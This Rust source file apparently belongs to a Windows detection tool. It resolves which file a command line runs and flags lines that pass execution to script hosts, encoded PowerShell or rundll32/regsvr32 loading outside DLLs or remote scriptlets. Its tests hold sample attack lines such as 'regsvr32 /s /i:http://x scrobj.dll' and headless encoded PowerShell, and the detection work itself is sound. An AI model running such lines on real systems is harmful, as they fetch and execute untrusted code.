//! From a command line to the file it runs. Pure: the file system and the environment come in as functions.
use crate::{bait::encoded, inside::inside};

/// `%NAME%` replaced; an unknown name stays.
pub(super) fn expand(s: &str, var: &dyn Fn(&str) -> Option<String>) -> String {
    let (mut out, mut rest) = (String::new(), s);
    while let Some((before, after)) = rest.split_once('%') {
        out += before;
        match after.split_once('%').and_then(|(name, tail)| Some((var(name)?, tail))) {
            Some((value, tail)) => (out, rest) = (out + &value, tail),
            None => {
                out.push('%');
                rest = after;
            }
        }
    }
    out + rest
}

/// The first program of a command line and the rest.
fn split(line: &str) -> (String, &str) {
    let line = line.trim();
    if let Some(q) = line.strip_prefix('"') {
        let (file, rest) = q.split_once('"').unwrap_or((q, ""));
        return (file.trim().into(), rest.trim());
    }
    let word = line.split_whitespace().next().unwrap_or("");
    if !word.contains(['\\', '/']) {
        return (word.into(), line[word.len()..].trim()); // a bare name: "regsvr32 /s x.dll"
    }
    // unquoted with spaces: up to the first extension that ends a word, as Windows would find it
    let low = line.to_ascii_lowercase();
    let end = [".exe", ".dll", ".cmd", ".bat", ".com", ".scr"]
        .iter()
        .flat_map(|x| low.match_indices(x).map(|m| m.0 + x.len()))
        .filter(|&i| low[i..].chars().next().is_none_or(|c| c.is_whitespace() || c == ','))
        .min()
        .or_else(|| line.find(char::is_whitespace))
        .unwrap_or(line.len());
    (line[..end].into(), line[end..].trim())
}

/// The full path of the file a command line runs; empty when it cannot be told.
pub fn resolve(line: &str, windir: &str, var: &dyn Fn(&str) -> Option<String>, exists: &dyn Fn(&str) -> bool) -> String {
    let (file, _) = split(&expand(line, var));
    let file = file.trim_start_matches(r"\??\").replace('/', "\\");
    let low = file.to_ascii_lowercase();
    if file.is_empty() {
        return file;
    }
    if let Some(rest) = low.strip_prefix(r"\systemroot\") {
        return format!(r"{windir}\{}", &file[file.len() - rest.len()..]);
    }
    if low.starts_with(r"system32\") {
        return format!(r"{windir}\{file}");
    }
    if file.contains('\\') {
        return file;
    }
    let named = if low.contains('.') { file } else { file + ".exe" };
    [format!(r"{windir}\System32\{named}"), format!(r"{windir}\{named}"), format!(r"{windir}\System32\WindowsPowerShell\v1.0\{named}")].into_iter().find(|p| exists(p)).unwrap_or_default()
}

/// For a task that names only its program and the folder to start it in, or that leaves `.exe` out: the file, when it is there.
/// Only on a drive letter: asking for a file on a server would sign in there.
pub(super) fn beside(line: &str, dir: &str, var: &dyn Fn(&str) -> Option<String>, exists: &dyn Fn(&str) -> bool) -> Option<String> {
    let (file, _) = split(&expand(line, var));
    let file = file.trim_start_matches(r"\??\").replace('/', "\\");
    let path = if file.contains('\\') { file } else { format!(r"{}\{file}", expand(dir.trim().trim_matches('"'), var).replace('/', "\\").trim_end_matches('\\')) };
    let name = path.rsplit('\\').next().filter(|n| !n.is_empty())?;
    let path = if name.contains('.') { path } else { path + ".exe" };
    (path.as_bytes().get(1) == Some(&b':') && exists(&path)).then_some(path)
}

/// The file is a tool that runs what its arguments say: its own signature says nothing about that.
/// rundll32 and regsvr32 with a library of Windows itself are Windows' ordinary way of doing things.
pub fn runs_something_else(line: &str, windir: &str) -> bool {
    let (file, args) = split(line);
    let name = file.rsplit(['\\', '/']).next().unwrap_or("").to_ascii_lowercase();
    let args = args.to_ascii_lowercase().replace('/', "\\");
    match name.strip_suffix(".exe").unwrap_or(&name) {
        "cmd" | "powershell" | "pwsh" | "wscript" | "cscript" | "mshta" | "msbuild" | "installutil" | "bash" | "wsl" => true,
        "rundll32" | "regsvr32" => {
            let win = format!(r"{}\", windir.to_ascii_lowercase());
            let own = args.replace("%windir%", windir).replace("%systemroot%", windir).to_ascii_lowercase();
            own.contains("..") || own.contains("javascript:") || own.contains("http") || own.matches(":\\").count() != own.matches(&win).count() || own.contains(&format!("{win}temp\\")) || own.contains('%')
        }
        n => n.ends_with(".bat") || n.ends_with(".cmd") || n.ends_with(".vbs") || n.ends_with(".js") || n.ends_with(".ps1"),
    }
}

/// Also a program of Windows that hands a disguised line on (`conhost.exe --headless powershell -enc ...`). Only for a file of
/// Windows: any other is judged by its own signature, and must not get out of that with such words behind it.
pub fn is_tool(line: &str, file: &str, windir: &str) -> bool {
    names_a_tool(line, file, windir) || inside(file, windir) && encoded(line).is_some()
}

/// The line can have another name for the tool than its file: `%ComSpec% /c ...`.
pub fn names_a_tool(line: &str, file: &str, windir: &str) -> bool {
    runs_something_else(line, windir) || !file.is_empty() && runs_something_else(&format!("\"{file}\" {}", split(line).1), windir)
}

#[cfg(test)]
mod tests {
    use super::*;

    const W: &str = r"C:\Windows";

    fn r(line: &str) -> String {
        let var = |n: &str| match n.to_ascii_lowercase().as_str() {
            "programfiles" => Some(r"C:\Program Files".to_string()),
            "windir" | "systemroot" => Some(W.to_string()),
            _ => None,
        };
        resolve(line, W, &var, &|p| p == r"C:\Windows\System32\cmd.exe" || p == r"C:\Windows\explorer.exe")
    }

    #[test]
    fn finds_the_file_of_a_command() {
        assert_eq!(r(r#""C:\Program Files\A b\a.exe" --x "y.exe""#), r"C:\Program Files\A b\a.exe");
        assert_eq!(r(r"C:\Program Files\A b\a.exe --x C:\y.exe"), r"C:\Program Files\A b\a.exe");
        assert_eq!(r(r"%ProgramFiles%\Z\z.exe /q"), r"C:\Program Files\Z\z.exe");
        assert_eq!(r(r"\SystemRoot\System32\x.exe"), r"C:\Windows\System32\x.exe");
        assert_eq!(r(r"system32\y.exe -k"), r"C:\Windows\system32\y.exe");
        assert_eq!(r(r"\??\C:\d\e.exe"), r"C:\d\e.exe");
        assert_eq!(r("cmd /c echo"), r"C:\Windows\System32\cmd.exe");
        assert_eq!(r("explorer.exe"), r"C:\Windows\explorer.exe");
        assert_eq!(r(r"C:\a.exe.config\b.exe"), r"C:\a.exe.config\b.exe");
        assert_eq!(r("nowhere.exe"), "");
        assert_eq!(r(""), "");
        assert_eq!(r(r"%nope%\a.exe"), r"%nope%\a.exe");
        assert_eq!(r("100%"), "");
    }

    #[test]
    fn finds_the_file_next_to_the_folder_a_task_starts_in() {
        let up = r"C:\Users\u\Up\up.exe";
        let var = |n: &str| (n == "APPDATA").then(|| r"C:\Users\u".to_string());
        for (line, dir) in [("up.exe", r"C:\Users\u\Up"), ("up", "\"C:/Users/u/Up/\""), ("up.exe /s", r"%APPDATA%\Up\"), (r"C:\Users\u\Up\up", ""), (r#""C:\Users\u\Up\up""#, "")] {
            assert_eq!(beside(line, dir, &var, &|p| p == up).as_deref(), Some(up), "{line} {dir}");
        }
        for (line, dir) in [("up.exe", ""), ("up.exe", r"\\server\x"), ("", r"C:\Users\u\Up"), ("down.exe", r"C:\Users\u\Up")] {
            assert_eq!(beside(line, dir, &var, &|p| p == up || p.starts_with('\\')), None, "{line} {dir}");
        }
    }

    #[test]
    fn tells_the_tools_that_run_other_things() {
        let hidden = |f: &str| format!("\"{f}\" --headless powershell -enc dwBpAG4AeQAgAHQAZQBzAHQA");
        for (f, tool) in [(r"C:\Windows\System32\conhost.exe", true), (r"C:\Users\u\AppData\Roaming\up.exe", false), (r"C:\Windows2\up.exe", false)] {
            assert_eq!(is_tool(&hidden(f), f, W), tool, "{f}");
        }
        assert!(!is_tool(r"C:\Windows\System32\conhost.exe --headless a.exe", r"C:\Windows\System32\conhost.exe", W));
        for (line, file, tool) in [
            ("%ComSpec% /c start evil", r"C:\Windows\System32\cmd.exe", true),
            (r"%tool% C:\Users\a\evil.dll,Run", r"C:\Windows\System32\rundll32.exe", true),
            (r"%tool% C:\Windows\System32\a.dll,Run", r"C:\Windows\System32\rundll32.exe", false),
            (r"%windir%\a.exe", r"C:\Windows\a.exe", false),
            ("%nothing%", "", false),
        ] {
            assert_eq!(is_tool(line, file, W), tool, "{line}");
        }
        let s = |l: &str| runs_something_else(l, W);
        assert!(s("cmd.exe /c start evil"));
        assert!(s(r#""C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -enc AAAA"#));
        assert!(s(r"C:\Users\a\x.bat"));
        assert!(!s(r"C:\Program Files\A\a.exe"));
        assert!(!s(r"C:\Windows\system32\rundll32.exe Windows.Storage.ApplicationData.dll,CleanupTemporaryState"));
        assert!(!s(r"%windir%\system32\rundll32.exe /d %windir%\system32\acproxy.dll,PerformAutochkOperations"));
        assert!(s(r"rundll32.exe C:\Users\a\evil.dll,Run"));
        assert!(s(r"rundll32.exe C:\Windows\x.dll,Run C:\Users\a\b.dll"));
        assert!(s(r"rundll32.exe C:\Windows\Temp\x.dll,Run"));
        assert!(s(r"rundll32.exe %appdata%\x.dll,Run"));
        assert!(s(r"regsvr32 /s /i:http://x scrobj.dll"));
    }
}
